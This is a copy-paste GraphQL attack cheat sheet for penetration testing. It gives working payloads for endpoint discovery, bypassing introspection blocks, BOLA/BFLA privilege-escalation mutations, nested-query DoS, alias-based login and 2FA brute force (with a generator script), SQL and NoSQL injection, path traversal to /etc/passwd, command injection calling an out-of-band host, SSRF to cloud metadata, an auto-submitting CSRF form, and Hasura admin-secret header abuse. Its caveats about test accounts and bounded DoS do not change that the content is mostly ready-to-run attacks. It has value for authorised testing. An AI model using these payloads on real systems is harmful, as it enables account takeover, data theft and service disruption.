# Payloads & Cheat Sheet

Copy-paste library, organized **by goal**. Replace `‹…›` placeholders, keep brute force on
your own test accounts, and keep DoS PoCs bounded. Legend: `‹…›` placeholder · `★`
high-signal.

---

## 0. Detect & fingerprint

```json
{"query":"{__typename}"}                                   // GraphQL? → data.__typename
{"query":"{__schema{queryType{name} mutationType{name} subscriptionType{name}}}"}
```
```bash
# endpoint sweep
for p in graphql v1/graphql api api/graphql graphql/console graphiql playground query gql; do
  curl -s "https://‹host›/$p" -H 'Content-Type: application/json' -d '{"query":"{__typename}"}' | grep -q __typename && echo "FOUND /$p"
done
# engine fingerprint
graphw00f -d -f -t https://‹host›/graphql
# methods: GET + form-urlencoded
curl -s 'https://‹host›/graphql?query=%7B__typename%7D'
curl -s https://‹host›/graphql -H 'Content-Type: application/x-www-form-urlencoded' --data 'query={__typename}'
```

---

## 1. Introspection (full)

```graphql
query IntrospectionQuery {
  __schema {
    queryType { name } mutationType { name } subscriptionType { name }
    types { ...FullType }
    directives { name description args { ...InputValue } locations }
  }
}
fragment FullType on __Type {
  kind name description
  fields(includeDeprecated: true) { name description args { ...InputValue } type { ...TypeRef } isDeprecated deprecationReason }
  inputFields { ...InputValue }
  interfaces { ...TypeRef }
  enumValues(includeDeprecated: true) { name description isDeprecated deprecationReason }
  possibleTypes { ...TypeRef }
}
fragment InputValue on __InputValue { name description type { ...TypeRef } defaultValue }
fragment TypeRef on __Type { kind name ofType { kind name ofType { kind name ofType { kind name } } } }
```
⚑ Errors? delete `onOperation`/`onFragment`/`onField`. Pipe the JSON to InQL / GraphQL Voyager.

---

## 2. Introspection-disabled recovery

```json
// regex-whitespace bypass
{"query":"query{__schema\n{queryType{name}}}"}
{"query":"query {__schema ,{queryType{name}}}"}
```
```http
# GET-method bypass
GET /graphql?query=query%7B__schema%7BqueryType%7Bname%7D%7D%7D HTTP/1.1
```
```json
// field-suggestion leak (read the error's "Did you mean")
{"query":"{ userr }"}
// targeted type walk
{"query":"{__type(name:\"User\"){name fields{name type{name kind ofType{name}}}}}"}
```
```bash
clairvoyance -o schema.json -w /usr/share/wordlists/graphql.txt https://‹host›/graphql
```

---

## 3. BOLA / BFLA

```graphql
# by-id over-read
{ product(id: 3){ id name listed price } }
{ user(id:"‹victim›"){ id email passwordHash isAdmin } }
# relay node + global-ID forge
{ node(id:"‹global-id›"){ __typename ... on Invoice{ total pdfUrl } } }
# nested pivot
{ me{ orders{ items{ product{ supplier{ costPrice } } } } } }
# privileged mutation (BFLA)
mutation { updateUser(id:"‹self›", input:{ role:"ADMIN" }){ id role } }
mutation { deleteUser(id:"‹victim›"){ ok } }
```
```bash
echo -n "User:1001" | base64        # global-ID forge: decode → change → re-encode → node(id:)
echo -n VXNlcjoxMDAx | base64 -d
```
```json
// mass assignment / BOPLA via variables
{"query":"mutation($i:UpdateUserInput!){updateUser(input:$i){id role}}",
 "variables":{"i":{"id":"‹self›","role":"ADMIN","emailVerified":true}}}
```

---

## 4. DoS (bounded PoCs — measure, then stop)

```graphql
# deep nesting (extend depth gradually)
{ post{author{posts{author{posts{author{posts{id}}}}}}} }
# alias overloading (raise N gradually)
{ a1:search(q:"x"){id} a2:search(q:"x"){id} a3:search(q:"x"){id} /* …aN */ }
# field duplication
{ me{ email email email email email email } }
# directive overloading
{ me{ email @include(if:true) @include(if:true) @include(if:true) } }
# unbounded list
{ posts(first: 99999999){ comments(first: 99999999){ author{ name } } } }
# circular fragment (often rejected — tests the planner)
fragment A on Query{ ...B }  fragment B on Query{ ...A }  query{ ...A }
```

---

## 5. Batching & alias brute (your own test accounts)

```json
// array batching
[{"query":"mutation{login(user:\"carlos\",password:\"p1\"){token}}"},
 {"query":"mutation{login(user:\"carlos\",password:\"p2\"){token}}"}]
```
```graphql
# alias login brute
query { a:login(u:"carlos",p:"123456"){success} b:login(u:"carlos",p:"password"){success} }
# OTP / 2FA sweep (4-digit space)
mutation { c0000:verify2FA(otp:"0000"){token} c0001:verify2FA(otp:"0001"){token} /* … */ c9999:verify2FA(otp:"9999"){token} }
# discount/coupon enumeration
query { d1:isValidDiscount(code:1){valid} d2:isValidDiscount(code:2){valid} }
```
```python
# generate an N-alias OTP mutation body
print("mutation{" + " ".join(f'c{i:04d}:verify2FA(otp:"{i:04d}"){{token}}' for i in range(10000)) + "}")
```

---

## 6. Injection via resolvers

```graphql
# SQLi (→ ../sqli)
{ product(id:"1 UNION SELECT username,password FROM users-- -"){ name } }
{ products(sort:"name;SELECT pg_sleep(5)-- -"){ id } }
# path traversal (→ ../lfi-path-traversal)
{ report(path:"../../../../etc/passwd"){ content } }
```
```json
// NoSQLi (→ ../nosqli)
{"query":"query($f:JSON){login(filter:$f){token}}","variables":{"f":{"user":"admin","pass":{"$gt":""}}}}
// typed SQLi via variables
{"query":"query($id:String!){user(filter:$id){email}}","variables":{"id":"' OR 1=1-- -"}}
```
```graphql
# OS command (→ ../command-injection)
{ ping(host:"127.0.0.1; curl http://‹ID›.oast.site"){ output } }
# SSRF (→ ../ssrf)
{ fetchUrl(url:"http://169.254.169.254/latest/meta-data/"){ body } }
mutation { createWebhook(url:"http://‹ID›.oast.site/"){ id } }
```

---

## 7. CSRF PoC

```html
<!-- GET CSRF -->
<img src="https://‹host›/graphql?query=mutation%7BchangeEmail(email%3A%22attacker%40evil.test%22)%7Bok%7D%7D">

<!-- form-urlencoded POST CSRF -->
<form action="https://‹host›/graphql" method="POST">
  <input name="query" value="mutation{changeEmail(email:&quot;attacker@evil.test&quot;){ok}}">
</form>
<script>document.forms[0].submit()</script>
```

---

## 8. Persisted-query (APQ) / operationName

```json
// APQ hash-only probe (PersistedQueryNotFound ⇒ APQ live)
{"extensions":{"persistedQuery":{"version":1,"sha256Hash":"‹sha256(query)›"}}}
// register: hash + full query
{"query":"{__typename}","extensions":{"persistedQuery":{"version":1,"sha256Hash":"‹sha256(query)›"}}}
// operationName selection
{"query":"query Safe{me{id}} mutation Evil{deleteUser(id:\"2\"){ok}}","operationName":"Evil"}
```

---

## 9. Hasura / auto-generated API

```graphql
# filter-operator oracle
{ users(where:{password:{_like:"a%"}}){ id } }
{ users(where:{ssn:{_regex:"^123"}}){ id } }
# aggregate exfil
{ users_aggregate(where:{is_admin:{_eq:true}}){ aggregate{ count } } }
# auto-CRUD BFLA
mutation { update_users(where:{id:{_eq:"‹self›"}}, _set:{role:"admin"}){ affected_rows } }
```
```http
x-hasura-role: admin
x-hasura-admin-secret: ‹guess/leak›
```

> Pick the smallest query that proves the point, keep batching/brute on your own test
> accounts, bound every DoS PoC, and route all OOB/SSRF to your own collaborator host.
